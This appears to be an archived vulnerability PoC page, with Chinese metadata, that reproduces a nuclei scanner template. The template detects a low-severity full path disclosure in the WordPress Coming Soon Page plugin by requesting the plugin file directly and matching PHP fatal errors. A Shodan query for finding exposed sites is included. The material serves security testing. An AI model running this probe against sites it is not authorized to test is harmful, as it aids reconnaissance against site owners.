---
title: 'wp-responsive-fpd: WordPress Coming Soon Page - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Coming Soon Page
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-responsive-fpd.yaml
biupoc_url: https://poc.biu.life/ti/n3N71v2LwT7ckK-HP9z1rRLodfMxeOyWeOKuTX5AAJhMjx-U319x3lGAf33HYgwk_5vSKWOSy9rpvvwdrHFPj3FfDHRsJivo0HiT7GnqdBHZRbg5jdLTaGw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-responsive-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-responsive-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20212238200
- https://cve.imfht.com/poc_detail/ccdd86b568370c74f8b2631e62a0508d5662d0a2
---

# wp-responsive-fpd: WordPress Coming Soon Page - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/n3N71v2LwT7ckK-HP9z1rRLodfMxeOyWeOKuTX5AAJhMjx-U319x3lGAf33HYgwk_5vSKWOSy9rpvvwdrHFPj3FfDHRsJivo0HiT7GnqdBHZRbg5jdLTaGw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Coming Soon Page
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress Coming Soon Page & Maintenance Mode plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-responsive-fpd

info:
  name: WordPress Coming Soon Page - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress Coming Soon Page & Maintenance Mode plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/responsive-coming-soon/
  metadata:
    max-request: 1
    verified: true
    shodan-query: "/responsive-coming-soon/"
  tags: debug,wp,wp-plugin,wordpress,fpd,vuln,responsive-coming-soon

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/responsive-coming-soon/responsive-coming-soon.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "/plugins/responsive-coming-soon/")'
          - 'contains_all(body, "Fatal error", "Call to undefined function")'
        condition: and
# digest: 4a0a004730450220147b394322d9121a5b19d358d6fb47973b8ee14ca1df6c91d3bbea6e008152180221008811794e21cacc235fa7ab0692dbbb561324695d18af9d7105bba5fb044ac480:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-responsive-fpd-wordpress-coming-soon-page-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-responsive-fpd-wordpress-coming-soon-page-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-responsive-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-responsive-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20212238200
- https://cve.imfht.com/poc_detail/ccdd86b568370c74f8b2631e62a0508d5662d0a2
